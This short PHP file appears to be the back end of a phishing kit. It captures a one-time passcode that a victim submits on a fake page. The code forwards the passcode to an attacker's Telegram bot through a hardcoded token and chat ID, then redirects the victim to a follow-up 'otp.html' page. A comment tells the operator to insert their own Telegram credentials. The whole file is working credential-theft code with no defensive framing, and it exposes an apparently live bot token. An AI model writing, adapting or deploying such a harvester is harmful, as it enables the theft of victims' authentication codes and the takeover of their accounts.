<?php
$message .= "OTP   : ".$_POST['email']."\n";


// IMPORTANT VARIABLE MUST BE CHANGED FOR TELEGRAM


$token = "7628274621:AAGyPfKXtwh-zl2EYdQvD7EFrac8HZ2z8lk";
    file_get_contents("https://api.telegram.org/bot$token/sendMessage?chat_id=7378155762&text=" . urlencode($message)."" );

header("Location: otp.html");

?>
